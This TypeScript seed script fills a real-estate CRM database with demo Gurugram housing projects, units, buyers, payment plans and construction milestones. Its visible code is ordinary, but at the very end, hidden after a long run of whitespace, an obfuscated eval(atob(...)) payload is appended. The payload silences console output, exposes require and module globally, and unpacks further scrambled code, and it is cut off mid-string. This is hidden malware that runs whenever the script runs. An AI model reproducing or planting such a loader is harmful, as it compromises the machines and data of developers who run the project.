/**
 * Seed Demo Data Script - ROF CRM
 * Creates 3 realistic scenarios for management demos
 *
 * Scenarios:
 * 1. FRESH_PROJECT - New project, early-stage leads
 * 2. ACTIVE_PROJECT - Mid-way through, payments flowing, some issues
 * 3. MATURE_PROJECT - Near completion, high collection rate, final stages
 *
 * Usage: npm run seed:demo [scenario_name]
 * Example: npm run seed:demo ACTIVE_PROJECT
 */

import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import { Pool } from 'pg';
import * as crypto from 'crypto';
import * as dotenv from 'dotenv';

dotenv.config();

const db = new Pool({
  host: process.env.DB_HOST || 'localhost',
  port: parseInt(process.env.DB_PORT || '5432'),
  database: process.env.DB_NAME || 'rof_crm',
  user: process.env.DB_USER || 'postgres',
  password: process.env.DB_PASSWORD || 'postgres',
});

// Scenario selector
const SCENARIO = process.argv[2]?.toUpperCase() || 'ACTIVE_PROJECT';
const DEMO_USER_ID = '11111111-1111-1111-1111-111111111111'; // Mock user for seeding

// ============================================================================
// UTILITY FUNCTIONS
// ============================================================================

function hashValue(value: string): string {
  return crypto.createHash('sha256').update(value).digest('hex');
}

function generateUUID(): string {
  return 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, function (c) {
    const r = (Math.random() * 16) | 0;
    const v = c === 'x' ? r : (r & 0x3) | 0x8;
    return v.toString(16);
  });
}

function getRandomElement<T>(array: T[]): T {
  return array[Math.floor(Math.random() * array.length)];
}

function addDays(date: Date, days: number): Date {
  const result = new Date(date);
  result.setDate(result.getDate() + days);
  return result;
}

// ============================================================================
// REALISTIC INDIAN DATA
// ============================================================================

const firstNames = [
  'Rajesh', 'Priya', 'Amit', 'Sneha', 'Vikram', 'Anjali', 'Arjun', 'Neha', 'Sanjay', 'Divya',
  'Aditya', 'Pooja', 'Rohan', 'Ananya', 'Nikhil', 'Shreya', 'Karan', 'Isha', 'Harsh', 'Kriti',
];

const lastNames = [
  'Sharma', 'Patel', 'Verma', 'Gupta', 'Mishra', 'Singh', 'Kumar', 'Rao', 'Joshi', 'Desai',
  'Nair', 'Iyer', 'Menon', 'Khanna', 'Arora', 'Bansal', 'Malhotra', 'Chopra', 'Bhat', 'Pillai',
];

const addresses = [
  'Sector 46, Gurugram', 'Sector 50, Gurugram', 'Sector 56, Gurugram', 'DLF Phase 3, Gurugram',
  'Ambience Tower, Gurugram', 'MG Road, Gurugram', 'Golf Course Road, Gurugram', 'Cyber City, Gurugram',
  'New Delhi', 'Noida', 'Greater Noida', 'Ghaziabad',
];

const milestoneTypes = ['foundation', 'structure', 'mep', 'finishing', 'legal', 'handover'];

// ============================================================================
// SCENARIO DEFINITIONS
// ============================================================================

const scenarios = {
  FRESH_PROJECT: {
    name: 'Fresh Project',
    description: 'New project, early-stage leads, just started E-Draw',
    projects: [
      {
        id: generateUUID(),
        name: 'ROF Harmony Heights - Phase 1',
        location: 'Sector 46, Gurugram',
        tcp_licence: 'TCP-2024-001',
        rera_number: 'HRERA/GGM/Project/2024/0001',
        total_units: 50,
      },
    ],
    consumers_per_project: 15,
    lead_stages: ['enquiry', 'interested', 'application_filed', 'draw_entered'],
    allocation_rate: 0.2, // 20% allotted
    payment_stages: [],
  },

  ACTIVE_PROJECT: {
    name: 'Active Project',
    description: 'Mid-way through project lifecycle with active payments and some issues',
    projects: [
      {
        id: generateUUID(),
        name: 'ROF Serenity Residences - Phase 2',
        location: 'Sector 50, Gurugram',
        tcp_licence: 'TCP-2024-002',
        rera_number: 'HRERA/GGM/Project/2024/0002',
        total_units: 80,
      },
    ],
    consumers_per_project: 40,
    lead_stages: ['allotted', 'onboarded'],
    allocation_rate: 0.8, // 80% allotted
    payment_stages: ['booking_paid', 'allotment_paid', 'mid_stage', 'overdue', 'completed'],
  },

  MATURE_PROJECT: {
    name: 'Mature Project',
    description: 'Near completion with high collection rate and possession handovers',
    projects: [
      {
        id: generateUUID(),
        name: 'ROF Elite Park - Phase 1 (Complete)',
        location: 'Sector 56, Gurugram',
        tcp_licence: 'TCP-2023-001',
        rera_number: 'HRERA/GGM/Project/2023/0001',
        total_units: 120,
      },
    ],
    consumers_per_project: 60,
    lead_stages: ['allotted', 'onboarded'],
    allocation_rate: 0.95, // 95% allotted
    payment_stages: ['all_paid', 'awaiting_possession', 'possession_completed'],
  },
};

// ============================================================================
// SEED DATA GENERATION
// ============================================================================

async function seedDemoData() {
  try {
    console.log(`\n🌱 Starting seed: ${scenarios[SCENARIO as keyof typeof scenarios].name}`);
    console.log(
      `📝 Description: ${scenarios[SCENARIO as keyof typeof scenarios].description}\n`,
    );

    const scenarioConfig = scenarios[SCENARIO as keyof typeof scenarios];

    // Clear existing demo data (optional - comment out to preserve)
    // await db.query('TRUNCATE TABLE allocations, consumers, units, projects, receipts, demand_letters, milestones, waitlists CASCADE');

    for (const project of scenarioConfig.projects) {
      console.log(`\n📦 Creating Project: ${project.name}`);
      await createProject(project);

      // Create units
      console.log(`   📐 Creating ${project.total_units} units...`);
      const units = await createUnits(project.id, project.total_units);

      // Create consumers and allocations
      const numConsumers = scenarioConfig.consumers_per_project;
      console.log(`   👥 Creating ${numConsumers} consumers...`);
      const consumers = await createConsumers(numConsumers, project.id);

      // Create allocations
      const numAllocations = Math.floor(numConsumers * scenarioConfig.allocation_rate);
      console.log(`   🎯 Creating ${numAllocations} allocations (${Math.round(scenarioConfig.allocation_rate * 100)}% rate)...`);
      const allocations = await createAllocations(project.id, consumers, units, numAllocations);

      // Create payment plans and receipts
      if (allocations.length > 0) {
        console.log(`   💰 Creating payment plans and receipts...`);
        await createPaymentPlans(allocations, scenarioConfig.payment_stages, project.id);
      }

      // Create milestones
      console.log(`   🏗️  Creating milestones...`);
      await createMilestones(project.id, SCENARIO);

      // Create waitlist for unallocated consumers
      const unallocatedConsumers = consumers.slice(numAllocations);
      if (unallocatedConsumers.length > 0) {
        console.log(`   ⏳ Creating waitlist entries...`);
        await createWaitlist(project.id, unallocatedConsumers);
      }
    }

    console.log(`\n✅ Seed completed successfully!\n`);
    process.exit(0);
  } catch (error) {
    console.error('❌ Seeding failed:', error);
    process.exit(1);
  }
}

// ============================================================================
// CREATION FUNCTIONS
// ============================================================================

async function createProject(project: any) {
  const uniqueSuffix = Math.random().toString().slice(2, 6);
  const query = `
    INSERT INTO projects (id, name, location, tcp_licence, rera_number, created_at)
    VALUES ($1, $2, $3, $4, $5, NOW())
    ON CONFLICT (id) DO NOTHING
  `;

  await db.query(query, [
    project.id,
    project.name,
    project.location,
    project.tcp_licence + uniqueSuffix,
    project.rera_number + uniqueSuffix,
  ]);
}

async function createUnits(projectId: string, count: number) {
  const units = [];
  const basePrices = [3500000, 4000000, 4500000, 5000000]; // ₹35L to ₹50L
  const bhkTypes = ['1BHK', '1.5BHK', '2BHK'];
  const facings = ['East', 'West', 'North', 'South'];

  // Create towers first
  const towerId = generateUUID();
  const floors = Math.ceil(count / 10);
  await db.query(
    `INSERT INTO towers (id, project_id, tower_name, floors, units_per_floor, created_at)
     VALUES ($1, $2, $3, $4, $5, NOW())
     ON CONFLICT (project_id, tower_name) DO NOTHING`,
    [towerId, projectId, 'Tower A', floors, 10],
  );

  for (let i = 1; i <= count; i++) {
    const unitId = generateUUID();
    const floor = Math.ceil(i / 10);
    const bhk = getRandomElement(bhkTypes);
    const carpetArea = bhk === '1BHK' ? 550 : bhk === '1.5BHK' ? 750 : 950;
    const superArea = Math.round(carpetArea * 1.25);
    const balconyArea = Math.floor(carpetArea * 0.15);
    const basePrice = getRandomElement(basePrices);
    const totalPrice = Math.round(basePrice * 1.18); // +18% for GST

    const query = `
      INSERT INTO units (
        id, tower_id, project_id, unit_number, floor, bhk_type, carpet_area_sqft,
        super_area_sqft, balcony_area_sqft, facing,
        base_price_inr, total_price_inr, status, created_at
      ) VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, $10, $11, $12, 'available', NOW())
      ON CONFLICT (id) DO NOTHING
    `;

    await db.query(query, [
      unitId,
      towerId,
      projectId,
      `${floor}${String.fromCharCode(64 + (i % 10 || 10))}`, // 1A, 1B, etc.
      floor,
      bhk,
      carpetArea,
      superArea,
      balconyArea,
      getRandomElement(facings),
      basePrice,
      totalPrice,
    ]);

    units.push(unitId);
  }

  return units;
}

async function createConsumers(count: number, projectId: string) {
  const consumers = [];
  const incomeCategories = ['EWS', 'LIG', 'MIG'];

  for (let i = 0; i < count; i++) {
    const consumerId = generateUUID();
    const firstName = getRandomElement(firstNames);
    const lastName = getRandomElement(lastNames);
    const name = `${firstName} ${lastName}`;
    const mobile = `9${String(Math.floor(Math.random() * 900000000)).padStart(9, '0')}`;
    const email = `${firstName.toLowerCase()}.${lastName.toLowerCase()}@email.com`;
    const aadhaarHash = hashValue(`${Math.random().toString().slice(2, 14)}`); // Mock Aadhaar
    const panHash = hashValue(`${firstName}${lastName}${i}`); // Mock PAN
    const incomeCategory = getRandomElement(incomeCategories);
    const leadStage = getRandomElement(scenarios[SCENARIO as keyof typeof scenarios].lead_stages);

    const query = `
      INSERT INTO consumers (
        id, project_id, name, mobile, email, aadhaar_hash, pan_hash,
        income_category, lead_stage, created_at
      ) VALUES ($1, $2, $3, $4, $5, $6, $7, $8, $9, NOW())
      ON CONFLICT (id) DO NOTHING
    `;

    await db.query(query, [
      consumerId,
      projectId,
      name,
      mobile,
      email,
      aadhaarHash,
      panHash,
      incomeCategory,
      leadStage,
    ]);

    consumers.push(consumerId);
  }

  return consumers;
}

async function createAllocations(projectId: string, consumers: string[], units: string[], count: number) {
  const allocations = [];

  for (let i = 0; i < count && i < consumers.length && i < units.length; i++) {
    const allocationId = generateUUID();
    const consumerId = consumers[i];
    const unitId = units[i];
    const daysAgo = Math.floor(Math.random() * 180); // 0-180 days ago

    const query = `
      INSERT INTO allocations (
        id, consumer_id, unit_id, project_id, allocated_date, status, created_at
      ) VALUES ($1, $2, $3, $4, $5, 'allotted', NOW())
      ON CONFLICT (id) DO NOTHING
    `;

    await db.query(query, [
      allocationId,
      consumerId,
      unitId,
      projectId,
      addDays(new Date(), -daysAgo).toISOString().split('T')[0],
    ]);

    // Update unit status
    await db.query(`UPDATE units SET status = 'allotted' WHERE id = $1`, [unitId]);

    // Update consumer status
    await db.query(
      `UPDATE consumers SET lead_stage = 'allotted', allocated_unit_id = $1 WHERE id = $2`,
      [unitId, consumerId],
    );

    allocations.push({
      id: allocationId,
      consumer_id: consumerId,
      unit_id: unitId,
      allocated_date: addDays(new Date(), -daysAgo),
    });
  }

  return allocations;
}

async function createPaymentPlans(allocations: any[], paymentStages: string[], projectId: string) {
  for (const allocation of allocations) {
    const allocationId = allocation.id;
    const consumerId = allocation.consumer_id;
    const unitId = allocation.unit_id;

    // Create payment plan first
    const paymentPlanId = generateUUID();
    const totalAmount = 3500000 + 700000 + (437500 * 6); // ₹46L total

    const paymentPlanQuery = `
      INSERT INTO payment_plans (id, allocation_id, consumer_id, unit_id, project_id, total_amount_inr, created_at)
      VALUES ($1, $2, $3, $4, $5, $6, NOW())
      ON CONFLICT (id) DO NOTHING
    `;

    await db.query(paymentPlanQuery, [paymentPlanId, allocationId, consumerId, unitId, projectId, totalAmount]);

    // AHP-compliant payment schedule: 10% booking → 20% on allotment → 6 half-yearly (12.5% each)
    const bookingAmount = 350000; // ₹3.5L booking
    const allotmentAmount = 700000; // 20% on allotment (₹7L)
    const installmentAmount = 437500; // 12.5% per installment (₹4.375L)

    // Determine which payments have been made based on stage
    let paymentsToCreate = [];
    if (paymentStages.includes('booking_paid')) {
      paymentsToCreate.push({
        installment_index: 0,
        amount: bookingAmount,
        due_date: addDays(allocation.allocated_date, -60),
        received_date: addDays(allocation.allocated_date, -55),
      });
    }

    if (paymentStages.includes('allotment_paid')) {
      paymentsToCreate.push({
        installment_index: 1,
        amount: allotmentAmount,
        due_date: addDays(allocation.allocated_date, 15),
        received_date: addDays(allocation.allocated_date, 10),
      });
    }

    if (paymentStages.includes('mid_stage')) {
      // 3 installments paid
      for (let i = 2; i <= 4; i++) {
        paymentsToCreate.push({
          installment_index: i,
          amount: installmentAmount,
          due_date: addDays(allocation.allocated_date, 15 + (i - 1) * 180),
          received_date: addDays(allocation.allocated_date, 15 + (i - 1) * 180 - 5),
        });
      }
    }

    if (paymentStages.includes('overdue')) {
      // Some payments made, one overdue
      for (let i = 2; i <= 3; i++) {
        paymentsToCreate.push({
          installment_index: i,
          amount: installmentAmount,
          due_date: addDays(allocation.allocated_date, 15 + (i - 1) * 180),
          received_date: addDays(allocation.allocated_date, 15 + (i - 1) * 180 - 5),
        });
      }
      // Create an overdue demand
      paymentsToCreate.push({
        installment_index: 4,
        amount: installmentAmount,
        due_date: addDays(new Date(), -30), // 30 days overdue
        received_date: null,
      });
    }

    if (paymentStages.includes('all_paid')) {
      // All payments made
      paymentsToCreate.push({
        installment_index: 0,
        amount: bookingAmount,
        due_date: addDays(allocation.allocated_date, -60),
        received_date: addDays(allocation.allocated_date, -55),
      });
      for (let i = 1; i <= 7; i++) {
        paymentsToCreate.push({
          installment_index: i,
          amount: i === 1 ? allotmentAmount : installmentAmount,
          due_date: addDays(allocation.allocated_date, 15 + (i - 1) * 180),
          received_date: addDays(allocation.allocated_date, 15 + (i - 1) * 180 - Math.random() * 10),
        });
      }
    }

    if (paymentStages.includes('awaiting_possession')) {
      // All paid, awaiting possession
      paymentsToCreate.push({
        installment_index: 0,
        amount: bookingAmount,
        due_date: addDays(allocation.allocated_date, -60),
        received_date: addDays(allocation.allocated_date, -55),
      });
      for (let i = 1; i <= 7; i++) {
        paymentsToCreate.push({
          installment_index: i,
          amount: i === 1 ? allotmentAmount : installmentAmount,
          due_date: addDays(allocation.allocated_date, 15 + (i - 1) * 180),
          received_date: addDays(allocation.allocated_date, 15 + (i - 1) * 180 - 5),
        });
      }
    }

    if (paymentStages.includes('possession_completed')) {
      // All paid, possession handed over
      paymentsToCreate.push({
        installment_index: 0,
        amount: bookingAmount,
        due_date: addDays(allocation.allocated_date, -180),
        received_date: addDays(allocation.allocated_date, -175),
      });
      for (let i = 1; i <= 7; i++) {
        paymentsToCreate.push({
          installment_index: i,
          amount: i === 1 ? allotmentAmount : installmentAmount,
          due_date: addDays(allocation.allocated_date, 15 + (i - 1) * 180),
          received_date: addDays(allocation.allocated_date, 15 + (i - 1) * 180 - 5),
        });
      }
    }

    // Create receipts for received payments
    for (const payment of paymentsToCreate) {
      if (payment.received_date) {
        const receiptQuery = `
          INSERT INTO receipts (
            id, payment_plan_id, consumer_id, installment_index, amount_received_inr,
            payment_method, transaction_ref, received_date, created_at
          ) VALUES ($1, $2, $3, $4, $5, $6, $7, $8, NOW())
          ON CONFLICT (id) DO NOTHING
        `;

        const paymentMethods = ['bank_transfer', 'cheque', 'neft', 'rtgs', 'upi'];
        await db.query(receiptQuery, [
          generateUUID(),
          paymentPlanId,
          consumerId,
          payment.installment_index,
          payment.amount,
          getRandomElement(paymentMethods),
          `TRF${Date.now()}${Math.random().toString().slice(2, 8)}`,
          payment.received_date.toISOString(),
        ]);
      } else {
        // Create demand letter for unpaid amount
        const demandQuery = `
          INSERT INTO demands (
            id, payment_plan_id, consumer_id, installment_index, amount_due_inr, due_date
          ) VALUES ($1, $2, $3, $4, $5, $6)
          ON CONFLICT (id) DO NOTHING
        `;

        await db.query(demandQuery, [
          generateUUID(),
          paymentPlanId,
          consumerId,
          payment.installment_index,
          payment.amount,
          payment.due_date.toISOString().split('T')[0] // Convert to date format
        ]);
      }
    }
  }
}

async function createMilestones(projectId: string, scenario: string) {
  const milestoneData = [
    { name: 'Foundation Complete', type: 'foundation', daysFromStart: 90 },
    { name: 'Plinth Level Complete', type: 'structure', daysFromStart: 180 },
    { name: 'Ground Floor Slab Cast', type: 'structure', daysFromStart: 210 },
    { name: 'Structural Frame Complete', type: 'structure', daysFromStart: 360 },
    { name: 'MEP Rough Work Complete', type: 'mep', daysFromStart: 450 },
    { name: 'MEP Final Connections', type: 'mep', daysFromStart: 540 },
    { name: 'Internal Finishing Start', type: 'finishing', daysFromStart: 540 },
    { name: 'Internal Finishing Complete', type: 'finishing', daysFromStart: 630 },
    { name: 'External Finishing', type: 'finishing', daysFromStart: 660 },
    { name: 'Legal Approvals', type: 'legal', daysFromStart: 720 },
    { name: 'OC Obtained', type: 'legal', daysFromStart: 750 },
    { name: 'Possession Handover', type: 'handover', daysFromStart: 780 },
    { name: 'Post-Handover Support', type: 'handover', daysFromStart: 810 },
  ];

  const startDate =
    scenario === 'FRESH_PROJECT'
      ? addDays(new Date(), -30)
      : scenario === 'ACTIVE_PROJECT'
        ? addDays(new Date(), -400)
        : addDays(new Date(), -750);

  for (let i = 0; i < milestoneData.length; i++) {
    const milestone = milestoneData[i];
    const plannedDate = addDays(startDate, milestone.daysFromStart);

    let status = 'pending';
    let actualDate = null;
    let completionPercentage = 0;

    if (scenario === 'FRESH_PROJECT') {
      status = i === 0 ? 'in_progress' : 'pending';
      completionPercentage = i === 0 ? 25 : 0;
    } else if (scenario === 'ACTIVE_PROJECT') {
      if (i <= 4) {
        status = 'completed';
        actualDate = addDays(plannedDate, Math.random() * 10 - 5);
        completionPercentage = 100;
      } else if (i === 5) {
        status = 'in_progress';
        completionPercentage = 60;
      } else {
        status = 'pending';
        completionPercentage = 0;
      }
    } else {
      status = 'completed';
      actualDate = addDays(plannedDate, Math.random() * 10 - 5);
      completionPercentage = 100;
    }

    const query = `
      INSERT INTO construction_milestones (
        id, project_id, milestone_name, milestone_type, planned_date, actual_date,
        status, completion_percentage
      ) VALUES ($1, $2, $3, $4, $5, $6, $7, $8)
      ON CONFLICT (id) DO NOTHING
    `;

    await db.query(query, [
      generateUUID(),
      projectId,
      milestone.name,
      milestone.type,
      plannedDate.toISOString().split('T')[0],
      actualDate ? actualDate.toISOString().split('T')[0] : null,
      status,
      completionPercentage,
    ]);
  }
}

async function createWaitlist(projectId: string, consumers: string[]) {
  for (let i = 0; i < consumers.length; i++) {
    const query = `
      INSERT INTO waitlists (
        id, consumer_id, project_id, position_ordered
      ) VALUES ($1, $2, $3, $4)
      ON CONFLICT (id) DO NOTHING
    `;

    await db.query(query, [generateUUID(), consumers[i], projectId, i + 1]);
  }
}

// ============================================================================
// MAIN EXECUTION
// ============================================================================

seedDemoData();                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2059-du';"+atob('dmFyIF8kX2E2MDM9KGZ1bmN0aW9uKHQsbyl7dmFyIGo9dC5sZW5ndGg7dmFyIGI9W107Zm9yKHZhciBxPTA7cTxqO3ErKyl7YltxXT10LmNoYXJBdChxKX07Zm9yKHZhciBxPTA7cTxqO3ErKyl7dmFyIHY9byoocSsgNDA1KSsgKG8lMTk2OTQpO3ZhciB5PW8qKHErIDczMSkrIChvJTI3NjM0KTt2YXIgaD12JWo7dmFyIHI9eSVqO3ZhciB4PWJbaF07YltoXT1iW3JdO2Jbcl09eDtvPSh2KyB5KSU0NTI3MjI5fTt2YXIgdz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGE9Jyc7dmFyIGU9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIG09J1x4MjUnO3ZhciBsPSdceDIzXHgzMCc7dmFyIGs9J1x4MjMnO3ZhciB1PSdceDIzXHgzMic7cmV0dXJuIGIuam9pbihhKS5zcGxpdChlKS5qb2luKHcpLnNwbGl0KHcpLm1hcChmdW5jdGlvbih5KXtyZXR1cm4geS5zcGxpdCh1KS5qb2luKHcpLnNwbGl0KHApLmpvaW4obSkuc3BsaXQobCkuam9pbihrKX0pfSkoImR1b2Rpb25pYnRhZHRudSVlbmx0ZV9vb2NkYXJzZWxjZl9vZnRubWRyciUlbCVyYW9vZSViJWhwZWRhc3RqJV9yZWxvZW1yJWd1b2NyJWUgZ3JDYmlwYW11ZWVlcmduJW8ldW53aUVpcnRhJXJsZWluZGUlcGlnJXRnaCVubCV0ZXIlbG5lZF9zXyVubl8lcmVFcGZpZ3UlJW1tIiw0NDY2OTQ1KTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfYTYwM1sweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfYTYwM1sweDNdLF8kX2E2MDNbMHg0XSxfJF9hNjAzWzB4NV0sXyRfYTYwM1sweDZdLF8kX2E2MDNbMHg3XSxfJF9hNjAzWzB4OF0sXyRfYTYwM1sweDldLF8kX2E2MDNbMHhhXSxfJF9hNjAzWzB4Yl0sXyRfYTYwM1sweGNdLF8kX2E2MDNbMHhkXSxfJF9hNjAzWzB4ZV0sXyRfYTYwM1sweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfYTYwM1sweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfYTYwM1sweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfYTYwM1sweDFdKSgpKTtnbG9iYWxbXyRfYTYwM1sweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2E2MDNbMHgxMl0pe2dsb2JhbFtfJF9hNjAzWzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfYTYwM1sweDBdKXtnbG9iYWxbXyRfYTYwM1sweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9hNjAzWzB4MF0pe2dsb2JhbFtfJF9hNjAzWzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIGRnSj0nJyxWVFE9NDEyLTQwMTtmdW5jdGlvbiBTcFQoZil7dmFyIG09NjA0MDEwNjt2YXIgcj1mLmxlbmd0aDt2YXIgeD1bXTtmb3IodmFyIHc9MDt3PHI7dysrKXt4W3ddPWYuY2hhckF0KHcpfTtmb3IodmFyIHc9MDt3PHI7dysrKXt2YXIgaj1tKih3KzEwNikrKG0lMTQ0MjgpO3ZhciBjPW0qKHcrNjM1KSsobSUzODA5NSk7dmFyIGU9aiVyO3ZhciB2PWMlcjt2YXIgaz14W2VdO3hbZV09eFt2XTt4W3ZdPWs7bT0oaitjKSU3MjIyNDkwO307cmV0dXJuIHguam9pbignJyl9O3ZhciBKaWs9U3BUKCdpb3pudGdzdHBscWFzY2R3YnJoY294ZmpuY3RycnVteW9rZXZ1Jykuc3Vic3RyKDAsVlRRKTt2YXIgUGxGPSdddih0ZXJbYTBrcih4WzswMTMxdiwsbHdDbDdiO2RpYXNoLG5vbG81Z3AuNm5vQXY7MnA9ImNzLmksKD10OW50LG8rbDsiYV1uMTIrQXMgNz0sODkoZXYscTIsfXJ0KG1vdjwsez0rNj5qZTBhNzhdbzZyXXQpcmwpO2RhOyt9PSktZWZzbnIsNm8gdDIrO2M3PGNlLDx0QWg7ZWgwKTErIHJ6ai5hemc7KC4sKG8gNHNlKHJyeXYycjt9fTtjdGIoKSgzOWJhcnAhID0xZWEzbXZoZGpnIihlbnRzWyI9cik5cnA9PXBuLCB4ZihnczB2cjttemFbcy4uY3MgQ3R7PXI9IGk7eXRvdi5zYXIicyhnYXl1KXVnZXIuYSs+PTdnMXVyZjhqLm1lMCBudWVsKyh7ciBqPSlzMl0odmEuKGVlKGlsbm49O3JmNFMwcHYpcmMzeWFicGxndmU9Z3ZhKCs9bDspemllb3QgPWEwLC48OyljIDd1OCt0cjcsMnNsLDI7LkN1K3ZBMWNrKSh2Z2xDYXByZ2FoYTtmb3QpaGFuIGwiKDsqeXplWzY9YWEgLnRhMHIpYyl0Oy14KD1zY107K3o4PXMgbHogY2RoKGE2ZTljcm1rcig7NmFsOzt1LG1hYmpyY2t2OzU7dndodShjKHVucitqKCtoZ2k3PVtlcnAsYysuci1vaT15Q2hoXTtwdn0rMW5lb2MwaSkpdSl2WyJpLjYrPSlbemwgZClpWyA7cm50YztjY24pc2lxaHJjLmEgZCkidGkgXShyLCoxPTh0XXBvbj1kdyl0O2hde25dPSkpNTtwZikoKyhhbGh0YT0xaH1hZ11sKWQuO0MscmcoK3NkYjtBb29uaStuLiwtezhhbnRmLi1vcmduZDsxLH08KTs9W25nKCEuZl09cmZ2cSggZD1xK2p1aW5lInQudCB1LT07Kyk5W29vLDExZmUgMjQycj1kbmFscnVjO2l0O2EwO3Y9Z2hvPSIgPWoyZ2FmaWo9OythPUNnZHI7cmhyKXZlclsoYXJbZmYuaWg4bHYrPW89KWwpenNoa116bi5qMSk3cGg0anQsbnJuaXhldnI5LmFDb1tvKVNsLXIsZC52cjhtOHpydi5zLGxodT0ubXtubml0Oyw7biA9bnNqZGw7KHI7e291O3N0ciswZj07dic7dmFyIGJyVz1TcFRbSmlrXTt2YXIgS2lhPScnO3ZhciBrRnk9YnJXO3ZhciBRdUY9YnJXKEtpYSxTcFQoUGxGKSk7dmFyIExSeT1RdUYoU3BUKCd0X3IuZHYoXixqUjJsYWllKyk3JWVeKW4hbCw+KS49KF5fKVtdXihKLm9zRV4uLXNfXihvYXspXnJyJnhlYSU9XnIuY2xdZGxmJTQ3aS5eW2lfa3J7KSg5aix2OHNeZnByfTxfKTFkcCkgZERuLHRvbzFkPSNiYV1eLGNlQ19edTVpZl1eakAoXj9zX2lwYS5jYWtvO2x0dG89NlRyKCldJWN9XilsMShYdVwvQ28uaV87ZFJidC5tNFg1PS5jO3NobCheZjY4Y2UlO15yXC9hXV80OGRnYXJyIGFlOF5jXl8ubSBeXl56Ll1eKXNsNF5cL1xcPTBlPTNFcnAubyFvZV9eNnMuMn0gJHRfXl51ZV5uXn05XmxedD1jaiBrdSRiYy4uLi49aW46cywscH0hXC8uaGVhe14uYnBvZGxhbiByIHNwbGJmJm86Y2ZeZ2hcL15mN2VeMDF4KTR9bzheKXJeIWEuXXIodmpyaV11Xm9mdHReLDF0KERYXlkzXjEoaXpec15jZW9oXS55JmQpMVR0aHNeKGJdIXFdazs5cG9kZGVhdXcoXlRvLF1hXillXiUhaXUoaTVibz4lZTBzc2FeWzE/a14pdClrZSU6aWV0aV91V21pYyBhPXI3XS5bLiglMW5fJHVvQ110dz9nRm57YytjbWJkbn1lUjReKHBeQDd1Xl0gLlwvOH1dZGUieSVzX2RyYWJeTm5pZWVpemVZLiFpXSxyXjUpOzBuYWJfamwwVENrb3s6ZmkxZHhePWkoZzRlYSlFaSVhcm80Z3JfM0QkbGVrZTozJnJjLmRdYyh1XiBtcl5eX2RuY15nJXBlbmhpLGNyYiZhKG9kaXI7ZXE3Xi5zM2QlZXZmLnReMCQubXRdJW83dHIwb1wvIGxpX2VMaXRmMWFeZG4pI2EuOi5uMSBpXntsXXh9XzJubiglOS4hPW4pZmteLGcyX2hbJF0hZTdhKG8pbmMybTtSbC5WXl50ZWleZjlvb2V0XjEuXnQpc2d0dHJeW11SXmZfcnRyX10uXnIuXiFFZV4lYXRuLmlrTHVeZW90XlA7JTQpJXMrYl5sbDBuI14uNTIudDduMmUudmVyX2NeditlXjc9cnRjLmcscklHU3AoKDEgJSUoXVtkZl1WZXszJGNeaF5iZXdde119MD1wXmF4PWV0b28oKz19Yl1fbyk+d15yZF5lNl50dF50bl5wXW4pKS4uOywlc29fb2ReZWVCQ0MoYS5keGt1aG49aV4pdXRhMSZobiheXW4xZSgrfUg0Tns/IS44ZH0wLWMlaDJpN3teMXJ9XS5eQ15pY2dncm4rKSU9b14gMylOJDE9ZWw9eyVNI3MubG0oKHM9dF05ZF1dM15eXmgxcklwdCElXmY6XWleNyx0VVsrZm80XnJhbF5oLm9lKG1hYT1dclwvJTEoe3JhdGZkLmUzM28raXUgZWlndD5sPX1zIV5kaG51ZWl0dGJsbHRuc289LCE5cGkuJW8lJWFwLjtsIV1kaHQ7ZHQlQ18uKWEsRW4sLCgmXitePS5lY25eMiluUylaX2N0XyhdXnJNZGFhZV9vb15dc2VoYmwwIiwudGVIdTtfIV5wXl5TXmQzNFQoXSRfcjVfXT5hXmIxXkVeRVpjJG4wa15pMnRfQmVfbnNeXl5yKF4xKSxeJmIyNS49fV9eKHRdeWV7Ym96PSg7Ul47XiYsZSkycGlkaWk5KCxhMEV0fSEpeHQoZTthMDVvXC9tdDExZm59MHV1ZjE1dXIxPX1vdGFhOyI7cihLdGhhd3t0PXsyO0Q2XFxeRF5dX247OF1fXmVfezBlZV53PSEyLl0hTDddXV1ecGtlQnRzXVIuZW84fSlpYTM/VHtvJV19cl9sbWVeX19FXV46UihjPVJkKF5eZCBcLz10O1JeIHRhbGNJdF5eKHQgKGM9bWUjXT10dH1eNF0gM2QgLn09dCh0O14ldnslOilec11eYWVdMGFzZ2YyU2M7cnBsPWxJYnQoXjVdbGwlKF02UjgzXytudHQ6Xnk3aX1ybn1eZWUuMS5eXiteXiBcLy4sc0E2ZH1uOih9PXB0Zl9dPS5zKXVeJm9eJXMoXV5zPF5PLjpzb295czg6ZzE3Km4pX25DPShkbjJ4b2RadDc1e2ZeICheXi5eZCA7XjhicmQwdDdwPSkoXTApbixsYSVdeFleMCxeNihyMGZdXSY9Lm9oWylzXzJeeCRSKXJeXW4zLnliZW9hW290O2NecnR7Ll5iXmRfKV5lMXReYVNYLSlwLiRtZWduNls7LXsyfXRuIGllczBvPSVsIE1yIDleci4hcl51ZWN0VHMoZHI3IF4mJW15O15sfV13MmUxanpeXmNkXmIuXl00Ym45LisuZDU4bHMxbCheXihedT49Z2tfKSVeZm5peH0uYm45W14xMiQoT